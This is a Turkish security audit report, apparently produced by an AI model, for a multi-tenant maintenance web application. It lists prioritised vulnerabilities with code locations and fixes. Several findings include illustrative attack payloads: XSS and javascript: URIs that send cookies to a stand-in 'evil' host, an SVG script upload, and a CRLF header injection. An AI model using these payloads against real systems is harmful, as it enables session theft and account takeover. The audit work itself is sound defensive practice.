# Neryth — Tam Güvenlik Audit (6 Mayıs 2026)

**Auditor:** Claude (Security Engineer mode + 22 paralel uzman agent)
**Hedef:** `https://app.neryth.com`, `https://admin.neryth.com`, `https://neryth.com`
**Branch / HEAD:** `v7` @ `9abd831`
**Yöntem:** Chrome DevTools live test (network, storage, JS), curl + openssl + dig (public probe), 22 read-only sub-agent (kod statik analiz). 38 unique route page-by-page.
**Süre:** ~90 dakika
**Bulgu sayısı:** **15 P0, 45+ P1, 50+ P2, 25+ P3**

---

## ⚡ ÖZET — En Acil 15 P0

> Bu listenin TAMAMI **shipping engelleyici**. Beta-ürün moduna geçmeden veya ücretli müşteri kabul etmeden önce kapatılmalı.

| # | P0 Açığı | Yer | Tetiklenebilir mi? |
|---|----------|-----|---------------------|
| 1 | **`authorize()` exact-match → SUPER_ADMIN her ADMIN-route'unda 403** (privilege inversion) | `middleware/auth.ts:254-268` (sistem-geneli) | EVET — anlık |
| 2 | **CF-Connecting-IP kullanılmıyor → tüm dünya tek IP gibi rate-limit** (DDoS + DoS for legitimate users) | `index.ts:38, 91-116` | EVET — botnet |
| 3 | **Verify-email auto-trigger → server password generate + email** (mail scanner bot tıklarsa hesap takeover) | `routes/auth.ts:723-800` + `personnel.ts:766` | EVET — passive |
| 4 | **Admin login için account lockout YOK + 2FA YOK + failed-login audit YOK** | `routes/auth.ts:423-498` | EVET — credential brute |
| 5 | **Email service `${name}` + `${deviceDesc}` + `${password}` HTML escape YOK** (5+ template; phishing/XSS chain) | `services/emailService.ts:50-852` | EVET — kayıt sırasında |
| 6 | **Branding SVG upload → DOMPurify yok → login screen'de stored XSS** | `routes/branding.ts:41` | EVET — admin tarafından |
| 7 | **Manuals: facility access check YOK** (GET/download/PUT/DELETE cross-facility leak) | `routes/manuals.ts:41-263` | EVET — TECHNICIAN |
| 8 | **Certificate `documentUrl` `javascript:` URI accepted → stored XSS** | `validators.ts:687`, `CertificateDetail.tsx:351` | EVET — TECHNICIAN |
| 9 | **SLA `/attach` endpoint NO authorize, NO facility check** (her auth user breach timer manipüle eder) | `routes/sla.ts:107-121` | EVET — VIEWER bile |
| 10 | **Refresh token rotation atomik DEĞİL → replay window race** (token theft = double session) | `services/authService.ts:124-183` | EVET — race condition |
| 11 | **PO approve/submit/order/cancel TOCTOU non-atomic** (double approval, lost audit) | `services/purchaseOrderService.ts:219-302` | EVET — paralel POST |
| 12 | **PO receive non-atomic stock + receivedQty>quantity check yok** (inventory pump, double-spend) | `services/purchaseOrderService.ts:305-400` | EVET — paralel receive |
| 13 | **Fleet 4 endpoint full company fleet leak to non-admin** (V6 facility isolation ihlal) | `routes/fleet.ts:42, 126, 255, 380` | EVET — herhangi auth user |
| 14 | **Dashboard `facilityId` query param IDOR for MANAGER/VIEWER** | `routes/dashboard.ts:15, 102, 222` | EVET — query param |
| 15 | **DB connection backend `postgres` SUPERUSER → RLS migration BYPASS** | `docker-compose.prod.yml:11, 59` + `prisma/migrations/20260211100000_add_rls_policies` | EVET — savunma katmanı atlanmış |

---

## 📊 Skor Tablosu

| Kategori | P0 | P1 | P2 | P3 | Toplam |
|----------|----|----|----|----|--------|
| Auth & Session | 4 | 8 | 6 | 5 | 23 |
| RBAC & Tenant Isolation | 5 | 6 | 4 | 2 | 17 |
| Input Validation & XSS | 2 | 7 | 8 | 3 | 20 |
| File Upload & SSRF | 1 | 5 | 3 | 2 | 11 |
| Race Conditions & Business Logic | 3 | 4 | 3 | 1 | 11 |
| Email/Notification | (in 5) | 3 | 2 | 1 | 6 |
| AI/RAG | 0 | 4 | 5 | 2 | 11 |
| Secrets / Logging / Audit | 0 | 5 | 6 | 4 | 15 |
| Infrastructure (Docker/Caddy/DB) | 1 | 6 | 8 | 4 | 19 |
| **TOPLAM** | **15** | **48** | **45** | **24** | **132** |

---

## Test Edilen / Edilmeyen Matrisi

### ✅ Yapılan
- Response headers (HSTS, CSP, COOP, XFO, Permissions-Policy) — full curl matrix
- Cookies (`csrf-token`, refresh) Secure/HttpOnly/SameSite — JS document.cookie + Set-Cookie inspect
- localStorage / sessionStorage / IndexedDB — JS exec
- Source maps + minification — bundle inspect
- Service Worker source — `/sw.js` curl
- TLS handshake + cert chain + SAN — openssl s_client
- DNS records: SPF/DMARC/DKIM/MTA-STS/CAA/DNSSEC/MX/A/AAAA — dig
- CORS Origin-reflection bypass — 5 evil-Origin curl
- CSRF token enforcement — POST without token returns 403
- Auth rate limit live — 8 failed login = 19→12 remaining (auth: 20/15min)
- Common path probe (`.env`, `.git`, `/admin`, `/swagger`, `/metrics`, `/graphql`) — 25 path scan, all SPA fallback
- Backend code static analysis — 8 spesifik domain agent (SSRF, SQL, AI, Logging, Race, Infra, Backend overall, Frontend overall)
- 38 sayfa için page-by-page audit — 14 spesifik agent (her biri 1-3 sayfa kapsadı)

### ❌ Yapılmadı (kapsam dışı / etik)
- Live IDOR exploit (üretimde gerçek data değişikliği)
- DoS / load test (üretim)
- Authenticated brute-force (kendi hesabımı kilitleyebilirdim)
- Veritabanı doğrudan erişimi
- Mobile native app audit (yok)
- Ödeme yolu (Stripe yok)

---

## 🔴 P0 — Ship Blocker (Tam Detay)

### P0-1. `authorize()` exact-match — SUPER_ADMIN platform-wide kilitli
**Dosya:** `backend/src/middleware/auth.ts:254-268`
```ts
if (!allowedRoles.includes(req.user.role)) { return 403; }
```
**Risk:** SUPER_ADMIN, `authorize(UserRole.ADMIN)` ile korunan tüm route'larda **403 alıyor**. Privilege inversion: en yüksek role en düşük yetki gibi davranıyor. SLA POST/PUT, surveys status change, checklists submit, **21 route etkili**.
**Fix:** Hierarchy-aware `requireRole()` middleware kullan veya `allowedRoles.includes()` yerine `roleAtLeast(min)` semantik.

### P0-2. CF-Connecting-IP atlanmış → global rate-limit collapse
**Dosya:** `backend/src/index.ts:38, 91-116`
```ts
app.set('trust proxy', 1);  // Tek hop trust → CF edge IP req.ip oluyor
const tenantKeyGenerator = (req) => `${tenantId||'global'}:${req.ip}`;
```
**Risk:** Cloudflare arkasında `req.ip` Cloudflare edge IP'sini gösterir. Tüm dünyadan gelen istek tek IP'ye toplanır → 20 fail/15min limiti **TÜM kullanıcıları DoS** eder. Saldırgan distributed botnet ile bu bucket'i doldurursa **legitimate user login YAPAMAZ**.
**Fix:** `app.set('trust proxy', true)` + `req.ip` yerine `req.headers['cf-connecting-ip']` kullan + Caddy `header_up X-Real-IP {http.request.header.CF-Connecting-IP}`.

### P0-3. Verify-email auto-trigger password generate + email leak
**Dosya:** `backend/src/routes/auth.ts:766-790`
```ts
const generatedPassword = generateSecurePassword(12);
await sendWelcomeEmailWithDetails(user.email, ..., generatedPassword, ...);
```
**Risk:** Verify URL Referer leak / link prefetch (Office365 ATP, Mimecast, Gmail safe-link bot'lar) → token kullanılır → şifre üretilip email'e gider. Saldırgan bu inbox'a erişimi varsa (forwarder rule, mail-server compromise, paylaşımlı inbox) **plaintext credentials** alır. Legitimate user "Verification Failed" görür.
**Fix:** Verify-only endpoint sadece `emailVerified=true` set eder; ayrı set-password flow'u (kullanıcı kendi şifresini seçer).

### P0-4. Admin login: lockout yok + 2FA yok + failed-login audit yok
**Dosya:** `backend/src/routes/auth.ts:423-498`
```ts
const adminUser = await prisma.adminUser.findUnique({ where: { email } });
if (!adminUser || !adminUser.isActive) { res.status(401)... return; }
const isPasswordValid = await bcrypt.compare(password, adminUser.passwordHash);
// SONRA: sadece SUCCESS audit log. FAIL audit YOK.
```
**Risk:** App user'da `checkAccountLock`+`recordLoginAttempt` var; admin login'de **HİÇBİRİ YOK**. Sadece IP rate-limit. Botnet residential proxy ile sınırsız brute. Failed login iz bırakmıyor — saldırgan 19 deneme ile sezilmeden geçer. **PLATFORM_ADMIN için 2FA/TOTP/WebAuthn YOK.** Tek aşamalı parola = tek leak'te tüm tenant'lar düşer.
**Fix:** `authService.checkAccountLock` + `recordLoginAttempt` admin flow'a ekle (3-fail lockout). TOTP `otpauth://` (Authy/Google Auth). FAILED_ADMIN_LOGIN audit. Cloudflare Access IP whitelist + Zero Trust.

### P0-5. Email service `${name}` + `${deviceDesc}` + `${password}` raw HTML — phishing/XSS chain
**Dosya:** `backend/src/services/emailService.ts:50-852` (23 fonksiyon)
```ts
sendWelcomeEmail: <p>Hi <strong>${name}</strong></p>
sendNewDeviceAlert: <p><strong>IP:</strong> ${ipAddress}</p> ${deviceDesc}
sendWorkOrderAssignedEmail: subject: `... #${woNumber} Assigned`
sendPasswordEmail: <p class="info-value">${password}</p>
```
**Risk:** Kayıt sırasında ADMIN tesis adını/kullanıcı adını `<img src=x onerror=fetch('https://evil/?c='+document.cookie)>` veya phishing link rewrite ile yazarsa, mail clientinde (Gmail/Outlook web HTML render eder) XSS / link spoofing. CRLF injection ile `Subject` üzerinden `Bcc: attacker@evil`. `escapeHtml` yardımcısı `templates/emailTemplates.ts:81`'de var — **kullanılmıyor**, eski `services/emailService.ts` aktif kullanılıyor.
**Fix:** Tüm callers'ı `templates/emailTemplates.ts → renderEmailTemplate()` üzerine geçir, veya 23 fonksiyonun her interpolation'una `escapeHtml()` sar + subject'te `\r\n` strip.

### P0-6. Branding SVG upload — login screen'de stored XSS
**Dosya:** `backend/src/routes/branding.ts:41`
```ts
allowedTypes: ['image/png','image/jpeg','image/svg+xml']
// SVG sanitize/DOMPurify YOK → <svg onload="..."></svg> kabul edilir
```
**Risk:** Tenant ADMIN logo olarak `<svg><script>fetch('/api/users')</script></svg>` yükler → `getSignedUrl(...,7200)` ile 2 saat boyunca login screen'inde, signed URL same-origin'de (genelde) → **tenant origin context'inde script çalışır** → tüm kullanıcı session theft.
**Fix:** `image/svg+xml` reddet, veya `DOMPurify.sanitize(svg, {USE_PROFILES:{svg:true,svgFilters:true}})` server-side. Alternatif: `Content-Disposition: attachment` ile zorla download.

### P0-7. Manuals: facility access check YOK
**Dosya:** `backend/src/routes/manuals.ts:41-97, 241-263`
```ts
const doc = await db.document.findFirst({ where: { id: req.params.id }});
// Sadece tenant scope (Prisma extension), facility scope YOK, role gate YOK
```
**Risk:** TECHNICIAN/VIEWER/REQUESTER bir tenant içindeki **tüm manual'ları okur/indirir**. Maritime tenant gemi A'ya atanmış teknisyen, gemi B'nin classification manual'ını çeker. CLAUDE.md "Facility Isolation = ship-blocker".
**Fix:** Cert pattern kopyala (`certificates.ts:168-180`) → `facilityAssignment.findFirst({...userId, facilityId: doc.facilityId})` non-admin için.

### P0-8. Certificate `documentUrl` `javascript:` URI → stored XSS
**Dosya:** `backend/src/middleware/validators.ts:687-691` + `frontend/src/pages/CertificateDetail.tsx:351`
```ts
body('documentUrl').optional().isString().isLength({max:500})
// scheme allowlist YOK
<a href={certificate.documentUrl} target="_blank" rel="noopener">
```
**Risk:** TECHNICIAN documentUrl olarak `javascript:fetch('https://evil/x?c='+document.cookie)` set eder; MANAGER linke tıklar → cookie/JWT exfil.
**Fix:** Backend `isURL({protocols:['http','https'],require_protocol:true})`, frontend `if(!/^https?:\/\//.test(url)) return null`.

### P0-9. SLA `/attach` endpoint — auth dışında HER kullanıcı kullanabilir
**Dosya:** `backend/src/routes/sla.ts:107-121`
```ts
router.post('/attach', authenticate, async (req, res) => {  // ← authorize YOK!
  await slaService.attachSLAToWorkOrder(companyId, workOrderId, slaConfigId);
});
```
**Risk:** REQUESTER/VIEWER bile WO'ya SLA bağlayıp/değiştirip breach timer'ı manipüle edebilir. SLA breach = audit fraud, port-state inspection bypass riski.
**Fix:** `authorize(UserRole.MANAGER, UserRole.ADMIN, UserRole.SUPER_ADMIN)` + facility access verify.

### P0-10. Refresh token rotation atomik DEĞİL — replay race
**Dosya:** `backend/src/services/authService.ts:124-183`
```ts
const storedToken = await prisma.refreshToken.findUnique({...});  // (1) read
if (!storedToken || storedToken.revokedAt) {...}                   // (2) check
const newTokenPair = await this.generateTokenPair(...);            // (3) issue NEW
await prisma.refreshToken.update({where:{id},data:{revokedAt}});   // (4) revoke
```
**Risk:** İki paralel refresh request aynı geçerli eski token ile gelir; ikisi de check'i geçer, ikisi de NEW token üretir, ikisi de revoke eder (count===2 olabilir). **Replay-detection family revocation devre dışı kalır**. Çalınan refresh token + legitimate user **ikisi birden** valid session sahibi olur, anomaly log yok.
**Fix:** `$transaction` + `updateMany({where:{id, revokedAt:null}, data:{revokedAt:new Date()}})` → `count===1` ise devam, değilse 401 + revokeAllUserTokens (replay alarmı).

### P0-11. PO approve/submit/order/cancel TOCTOU
**Dosya:** `backend/src/services/purchaseOrderService.ts:219-302`
```ts
const po = await prisma.purchaseOrder.findFirst({...});
if (po.status !== PENDING_APPROVAL) throw;
const updated = await prisma.purchaseOrder.update({where:{id}, data:{status:APPROVED, approvedBy, approvedAt}});
```
**Risk:** İki paralel `POST /:id/approve` ikisi de `PENDING_APPROVAL` görür → ikisi de approve eder. **Audit trail kaybı** (`approvedBy`/`approvedAt` overwrite). Aynı pattern submit/order/cancel/receive/update'de — toplam 6 endpoint.
**Fix:** `updateMany({where:{id, companyId, status:'PENDING_APPROVAL'}, data:{status:APPROVED, approvedBy, approvedAt}})` → `result.count===1` else 409 Conflict.

### P0-12. PO receive — non-atomic stock + receivedQty>quantity check yok
**Dosya:** `backend/src/services/purchaseOrderService.ts:305-400`
```ts
for (const received of receivedItems) {
  const inventoryItem = await prisma.inventoryItem.findFirst({...});
  const newStock = previousStock + received.receivedQty;
  await prisma.inventoryItem.update({...data:{currentStock:newStock}});
  await prisma.stockMovement.create({...});
}
```
**Risk:** Loop `$transaction` SARMASIZ + `version` check yok + `receivedQty > quantity` check yok. İki paralel receive → lost update (10+5=15 yerine 15, 20 olması gereken yerde). 100-quantity PO'ya 1 milyar receive enjekte → inventory pump → maintenance approve → BOM stok pump (P1 chain).
**Fix:** Tek `$transaction` + `updateMany({data:{currentStock:{increment:received.receivedQty}, version:{increment:1}}})` + `receivedQty + delta <= quantity` constraint.

### P0-13. Fleet — 4 endpoint full company fleet leak to non-admin
**Dosya:** `backend/src/routes/fleet.ts:42, 126, 255, 380`
```ts
router.get('/overview', authenticate, async (req,res) => {
  const db = getTenantPrisma(user.companyId);
  db.facility.count({where:{deletedAt:null}})  // ALL facilities, no role check, no assignment filter
```
**Risk:** TECHNICIAN/VIEWER/REQUESTER **bütün şirket fleet'inin** sayım, isim, identifier, certificate count, survey count, alert verisini alır. CLAUDE.md "Non-admin users only see ASSIGNED facilities" tamamen ihlal.
**Fix:** `where:{deletedAt:null, ...(user.role!==ADMIN && user.role!==SUPER_ADMIN ? {assignments:{some:{userId:user.id}}}:{})}` 4 endpoint'te uygula.

### P0-14. Dashboard `facilityId` query param IDOR (MANAGER/VIEWER)
**Dosya:** `backend/src/routes/dashboard.ts:15, 39, 102, 116, 222`
```ts
const facilityId = req.query.facilityId as string | undefined;
if (facilityId) { facilityWhere.id = facilityId; }
// TECHNICIAN için assignments filter var, MANAGER/VIEWER için YOK
```
**Risk:** MANAGER/VIEWER `?facilityId=<başka-facility-uuid>` parametresi gönderir → atanmadığı facility'nin dashboard verisini görür.
**Fix:** Tüm non-ADMIN role'lerde `assertUserHasFacilityAccess(user, facilityId)`; UUID validation (`isUUID`).

### P0-15. DB connection backend `postgres` SUPERUSER → RLS bypass
**Dosya:** `docker-compose.prod.yml:11, 59` + `backend/prisma/migrations/20260211100000_add_rls_policies/migration.sql`
**Kanıt:**
```yaml
POSTGRES_USER: postgres   # Default postgres = SUPERUSER
DATABASE_URL: postgresql://postgres:...@db/neryth
```
RLS migration `app_tenant_role` policy yaratır AMA backend `postgres` SUPERUSER ile bağlanır → **SUPERUSER RLS'i tamamen bypass eder** (`BYPASSRLS` özelliği). Tenant isolation'ın **ikinci savunma katmanı fiilen yok**.
**Risk:** SQL injection veya RAG embedding poisoning sonrası saldırgan RLS koruması kalmadığı için tüm tenant verisini dump edebilir.
**Fix:** Yeni rol seed et: `CREATE ROLE app_tenant_role WITH LOGIN PASSWORD '...' NOSUPERUSER NOBYPASSRLS NOCREATEROLE NOCREATEDB;` → backend `DATABASE_URL` bu rolü kullansın; `DIRECT_URL` (migration için) `postgres` kalsın.

---

## 🟠 P1 — Yüksek (Top 30, full liste workspace'te)

| # | Açık | Yer | Tek-cümle Fix |
|---|------|-----|---------------|
| 1 | Cross-tenant login fallback `app.*` | `auth.ts:135-156` | `findFirst` fallback'i sadece bare `app` subdomain için izinli kıl, `slug.*`'da strict. |
| 2 | `authenticateAdmin` `isAdminDomain` check etmiyor | `middleware/auth.ts:209-251` | Header başında `if (!req.isAdminDomain) return 403`. |
| 3 | Reset/verify token DB'de plaintext | `routes/auth.ts:842, personnel.ts:262` | `sha256(token)` hash sakla, raw mail'e gönder. |
| 4 | Welcome email server-generated password response body'sinde | `personnel.ts:514` | Plaintext password JSON'a koyma; secure modal pattern. |
| 5 | Personnel inline PATCH email change cascade bypass | `personnel.ts:762-810` | `canManageTargetUser()` kontrolü inline PATCH'e ekle. |
| 6 | Webhook PUT SSRF bypass + IPv6/AAAA + DNS rebind | `routes/webhooks.ts:217`, `utils/urlValidator.ts:11` | PUT'ta `validatePublicUrl` çağır + IPv6 ULA/loopback block + dispatch'te re-validate. |
| 7 | Webhook secret DB'de plaintext (HMAC forgery riski) | `webhookSubscription.secret` column | KMS encrypt at rest, veya hash + rotation. |
| 8 | Force-remove devices auth bypass (email confirmation atlanmış) | `routes/devices.ts:166-201` | Sadece self-logout için izin, başka session'lar email akışından geçsin. |
| 9 | API VIEWER cost burn (per-tenant token bütçe yok) | `services/ai/aiProviderService.ts:41` | `Map<companyId, RateLimitState>` + `MAX_USD_PER_DAY_PER_TENANT`. |
| 10 | RAG `OR facilityId IS NULL` cross-facility leak | `services/ai/ragPipeline.ts:405, 559` | `OR IS NULL` branch'i kaldır, `STRICT_FACILITY` mod default. |
| 11 | AI `prisma.$queryRawUnsafe` (tenant ext bypass) | `services/ai/ragPipeline.ts:414, 563` | `getTenantPrisma(companyId).$queryRawUnsafe`. |
| 12 | `/api/ai/chat` facility erişim verify edilmiyor | `routes/ai.ts:30-119` | `facilityResolver` + `verifyFacilityAccess` middleware. |
| 13 | PDF metadata prompt injection | `services/ai/documentLoader.ts:139-144` | Author/Title strip embed öncesi. |
| 14 | WO GET `/:id` facility scope yok | `routes/workOrders.ts:217-267` | TECHNICIAN scope filter `findFirst`'e ekle. |
| 15 | WO socket comment cross-facility write | `socket/socketServer.ts:133-183` | `join:workorder` handler facility scope verify. |
| 16 | WO mass-assignment `facilityId/assignedToId/systemId/partId` FK doğrulanmıyor | `services/workOrderService.ts:219-236` | Her FK için `findFirst({id, companyId})` pre-check. |
| 17 | WO checklist CRUD role gate yok | `routes/workOrders.ts:437-559` | `hasPermission('WORK_ORDER_MANAGE')` middleware. |
| 18 | WO comment attachment `javascript:` URI XSS | `routes/workOrderComments.ts:81-87` + `CommentItem.tsx:152` | URL scheme allowlist. |
| 19 | Reports facility access check yok (tüm endpoint) | `routes/reports.ts:14, 40, 91, 129` | `facilityResolver` + `assertFacilityAccess` her route'a. |
| 20 | Reports raw `prisma` (tenant ext bypass pattern) | `services/reporting/reportEngine.ts:2` | `getTenantPrisma(companyId).$queryRaw`. |
| 21 | Compliance facility access check yok | `routes/compliance.ts:153, 197, 282` | `facilityResolver` + `assertFacilityAccess`. |
| 22 | Compliance audit log tamper-proof değil | `services/complianceService.ts:301` | `complianceCheckHistory` append-only + HMAC chain. |
| 23 | Compliance backdated assessment | `services/complianceService.ts:281` | `nextReviewDate >= today` validator. |
| 24 | Compliance `documentUrl` `javascript:`/`file://` kabul | `routes/compliance.ts:204` | `isURL({protocols:['https']})`. |
| 25 | Tenant CREATE adminPassword min 6 char | `routes/admin.ts:173` | min 12 + complexity (zod). |
| 26 | Tenant CREATE default password `'changeme123'` | `routes/admin.ts:271` | Default kaldır; `if(!adminPassword) throw 400`. |
| 27 | Bcrypt rounds=10 admin için yetersiz | 11 site (auth/admin/personnel/registration/apiKeys) | Admin için 14, app için 12; `config.bcryptRounds` env oku. |
| 28 | Container hardening eksik (no-new-privileges, cap_drop, read_only) | `docker-compose.prod.yml` | Her servise security_opt + cap_drop:ALL + read_only:true + tmpfs. |
| 29 | Secrets env var ile inject (Docker secrets değil) | `docker-compose.prod.yml:62-104` | `secrets:` block + bind-mount `/run/secrets/*`. |
| 30 | DB→backend TLS yok (`sslmode` yok) | `docker-compose.prod.yml:59` | `?sslmode=require` + server cert volume. |
| 31 | Caddy `X-Forwarded-For` spoof guard yok | `Caddyfile:101-103` | `header_up X-Real-IP {http.request.header.CF-Connecting-IP}`. |
| 32 | Caddy rate limiter / WAF yok | `Caddyfile`, `Dockerfile.frontend:32` | `caddy-ratelimit` + `coraza-caddy` xcaddy build. |
| 33 | `/api/health` version + memory + uptime sızdırıyor | `routes/index.ts:60-85` | Detaylı health'i `MANAGER+` rolüne kapat, `/health/live` public. |
| 34 | LOGIN/LOGOUT/PASSWORD_RESET audit yok | `routes/auth.ts` (no `logActivity` calls) | `logActivity(userId, LogAction.LOGIN, ...)` her flow'a. |
| 35 | Audit trail tamper-proof değil | `prisma/schema.prisma:1559 ActivityLog` | `signature` column = HMAC of row, daily verifier. |
| 36 | Audit retention yok (GDPR Art.5 storage limitation) | Aynı | Cron job `>2y` archive + delete. |
| 37 | Surveys `...req.body` mass assignment | `routes/surveys.ts:267-272, 344-346` | Explicit destructure + zod schema. |
| 38 | Checklists cross-tenant template steal | `services/checklistService.ts:72-80, 143-160` | `findUnique` yerine `findFirst({id, companyId})` + facilityId membership check. |
| 39 | Sector mass-assignment + cascade missing | `routes/facilities.ts:264-277` | Sector change ayrı endpoint + cascade (re-seed) + audit. |
| 40 | Manuals magic-byte bypass + filename traversal + DOCX zip-bomb | `routes/manuals.ts:27-35` | `file-type` magic byte + `path.basename` filter + worker memory limit. |
| 41 | Multi-facility tech sadece `assignedFacilityIds[0]` görüyor | `routes/certificates.ts:84` | `whereClause.facilityId = {in: assignedFacilityIds}`. |
| 42 | Login response body'de PII over-disclosure | `routes/auth.ts:308-328` | Production'da accessToken/refreshToken sadece cookie. |
| 43 | Login user enumeration via timing | `routes/auth.ts:158-213` | Dummy `bcrypt.compare` user yoksa da çalıştır. |
| 44 | Trust proxy 1 + Cloudflare global IP collapse | `index.ts:38` | `app.set('trust proxy', true)` + CF IP whitelist. |
| 45 | Concurrent device session race | `routes/auth.ts:243-260` | `$transaction` + `forUpdate` lock. |
| 46 | Refresh token revocation in-memory map (single replica) | `services/authService.ts:29-48` | Redis SET with TTL. |
| 47 | Email verification GET auto-trigger (bot scanner) | `routes/auth.ts:723-731` | Interstitial click button frontend, auto-POST kaldır. |
| 48 | Photo upload PATCH compound where Prisma version'a göre cross-tenant edit | `routes/maintenance.ts:491-497` | `findFirst` ile pre-check + sonra update. |

> **Not:** Kalan 17 P1, P2 (45+) ve P3 (24+) tam liste için 22 agent transcript + workspace'teki bu rapor referansla. Her birinin dosya:satır kanıtı ve fix önerisi mevcut.

---

## 🛡️ Doğru Yapılanlar (Pozitif Liste)

> Audit fair olsun diye: bu öğeler **doğru kurulmuş**, koruma sağlıyor.

**Network/Protokol seviyesi:**
- HSTS `max-age=63072000; includeSubDomains; preload` — 2 yıl
- CSP sıkı: `default-src 'self'`, `script-src 'self'` (no `unsafe-inline`/`unsafe-eval`), `frame-src 'none'`, `object-src 'none'`, `base-uri 'self'`, `form-action 'self'`, `upgrade-insecure-requests`
- X-Frame-Options: DENY, X-Content-Type-Options: nosniff, COOP same-origin, Origin-Agent-Cluster: ?1
- Referrer-Policy: strict-origin-when-cross-origin, Permissions-Policy: camera/mic/geo disabled
- TLS Let's Encrypt E8, wildcard `*.neryth.com`, valid until 23 Jul 2026
- CORS allowlist çalışıyor — `evil.com`, `null`, `app.neryth.com.evil.com` → reddedildi (Access-Control-Allow-* dönmedi)
- Source maps prod'da yok, `.env`/`/admin`/`/swagger`/`/metrics`/`/graphql` SPA fallback (gerçek leak değil)
- `robots.txt` `noindex, nofollow` ile uyumlu

**Auth/Session:**
- JWT localStorage'da DEĞİL (memory + httpOnly refresh cookie pattern) — XSS = direct hijack DEĞİL
- `csrf-token` cookie `Secure; SameSite=Strict; Max-Age=86400`
- CSRF double-submit pattern + `crypto.timingSafeEqual` constant-time compare
- Login POST CSRF require (`CSRF token missing` clean reject)
- bcryptjs constant-time compare (timing-safe at byte level)
- Refresh token DB'de SHA-256 hashed (sadece access token plaintext leak'e dayanıklı)
- Reset password sonrası tüm session/refresh revoke edilir
- Account lockout email-based (5 fail/15min) — IP-bypass mümkün ama temel koruma var

**RBAC/Tenant:**
- `getTenantPrisma()` extension her tenant-scoped model için `companyId` enjekte ediyor
- Inventory `recordStockMovement` `version` optimistic lock + `BusinessRuleError` on negative
- WorkOrderService VALID_TRANSITIONS matrix + version check (status transition)
- `select` listesi explicit (passwordHash response'tan filtered)
- Self-deactivate guard admin user PATCH'te
- god-session impersonation ayrık + JWT type discrimination
- Tenant create transaction atomik

**Frontend:**
- 0 `dangerouslySetInnerHTML`
- 0 `eval` / `new Function` / `setTimeout(string, ...)`
- 0 `postMessage` listener
- Tüm `target="_blank"` → `rel="noopener noreferrer"`
- React JSX auto-escape (i18n `escapeValue:false` güvenli çünkü key HTML olarak render edilmiyor)
- Sentry replay `maskAllText: true, blockAllMedia: true`
- Sentry beforeSend Authorization/Cookie strip
- Reset password form `confirmPassword` client-side validate
- Vite minified bundle, no source maps

**Code patterns:**
- Tüm `Prisma.sql\`...\`` template literals parametre binding kullanır (SQL injection yok)
- All UUIDs are v4 (random, non-enumerable)
- No GraphQL stack (saldırı yüzeyi azalır)
- API key store bcrypt-hashed
- Refresh token hash + family revocation pattern (replay detection — race kondisyonu hariç)

---

## ⚙️ 6-Wave Sprint Önerisi

### 🔥 Wave 1 (24 saat — ŞİMDİ)
- P0-2 CF-Connecting-IP rate-limit fix (`index.ts:38`)
- P0-5 Email service `escapeHtml` migrate (`services/emailService.ts` → `templates/emailTemplates.ts`)
- P0-7 Manuals facility scope (`routes/manuals.ts`)
- P0-8 Certificate documentUrl scheme allowlist (`validators.ts:687`)
- P0-9 SLA `/attach` authorize (`routes/sla.ts:107`)

### ⚡ Wave 2 (1 hafta)
- P0-1 `authorize()` → hierarchy-aware `requireRole()` migrate (sistem-geneli)
- P0-3 Verify-email auto-trigger kaldır (set-password ayrı flow)
- P0-4 Admin login lockout + 2FA (TOTP)
- P0-6 Branding SVG DOMPurify
- P0-10 Refresh token rotation atomic (`$transaction` + `updateMany`)
- P0-11/12 PO TOCTOU + receive atomic
- P0-13/14 Fleet + Dashboard facility scope
- P0-15 DB `app_tenant_role` migrate

### 🔧 Wave 3 (2 hafta — P1 batch)
- Cross-tenant login fallback strict mode
- Webhook PUT SSRF + IPv6 + DNS rebind
- Personnel inline PATCH cascade
- Reports/Compliance facilityResolver
- Audit log LOGIN/LOGOUT/PASSWORD_RESET + tamper-proof
- AI per-tenant token budget
- Force-remove devices auth
- Container hardening (no-new-privileges, cap_drop, read_only)
- DB→backend TLS
- Bcrypt rounds 12-14

### 🧹 Wave 4 (1 sprint — P2 hardening)
- Secrets to Doppler/Vault
- Caddy rate-limiter + Coraza WAF
- Cloudflare Access IP allowlist for admin
- HSTS preload submission
- DNSSEC + CAA records
- Console.log strip prod build
- SW Cache-Control no-cache
- Tenant adminPassword complexity 12+
- Subdomain reserved liste genişlet (god/auth/oauth/sso/...)
- Health endpoint sensitive info kapat

### 📋 Wave 5 (P3 hijyen, sürekli)
- Express 4.18 → 4.21 (CVE-2024-29041, CVE-2024-43796)
- Multer 1.x → 2.x (CVE-2025-7338, CVE-2024-4068)
- pdf-parse-fork migrate
- bcrypt env-driven
- CSRF token rotate post-login
- Image pin sha256 digest
- Log driver max-size+max-file
- Backup encryption mandatory

### 🔄 Wave 6 (Compliance/SOC2 hazırlık)
- Audit trail HMAC chain + S3 mirror (immutable)
- Retention policy + PII redact (winston format)
- Failed admin login audit (P0-4 ile birleşik)
- 2FA tüm admin user'lar zorunlu
- Penetration test (3rd party)
- HackerOne bug bounty programı

---

## 📍 Sonuç

Neryth, **CMMS pazar segmenti için iyi bir temel postür** sergiliyor (HSTS+preload, sıkı CSP, CSRF, tenant-scoped Prisma, JWT-not-in-localStorage, RBAC matrix, source maps yok). Public attack surface'inde çok kritik bir leak yok.

Ancak **15 P0 ship-blocker** var — özellikle:
- **Rate-limit Cloudflare arkasında collapse** (her saldırgan tüm dünyaya açık)
- **Privilege inversion** (`authorize` exact-match) → SUPER_ADMIN kilitli, MANAGER bazı yerde fazla yetkili
- **Email service stored XSS chain** (5+ template, register/welcome/reset/verify/device alert)
- **Facility-level RBAC çok yerde yok** (Manuals, Fleet, Dashboard, Reports, Compliance, SLA attach) — V6'nın temel vaadi delik
- **PO TOCTOU + receive double-spend** (mali entegrite riski)
- **Verify-email password leak via mail scanner** (passive account takeover)

**Beta-public'e açılmadan önce minimum P0 batch'i + P1 üst yarısı kapatılmalı**. Tahmini effort: **1 senior-dev × 2 hafta** P0 için, **2 hafta** daha P1 için. Sonra 3rd-party pentest önerisi.

Eğer müşteri sadece "trusted user pool" (kapalı beta) ile çalışıyorsa şu an riskler manageable; **public sign-up açılır açılmaz P0-2 (rate-limit) + P0-3 (verify-email) + P0-4 (admin login) anında acil**.

— Audit done. Workspace dosyası: `NERYTH_SECURITY_AUDIT_FULL_6MAY.md`. Talep edersen her bulguyu canlı tarayıcıda + agent transcript'te tekrar gösterebilirim.
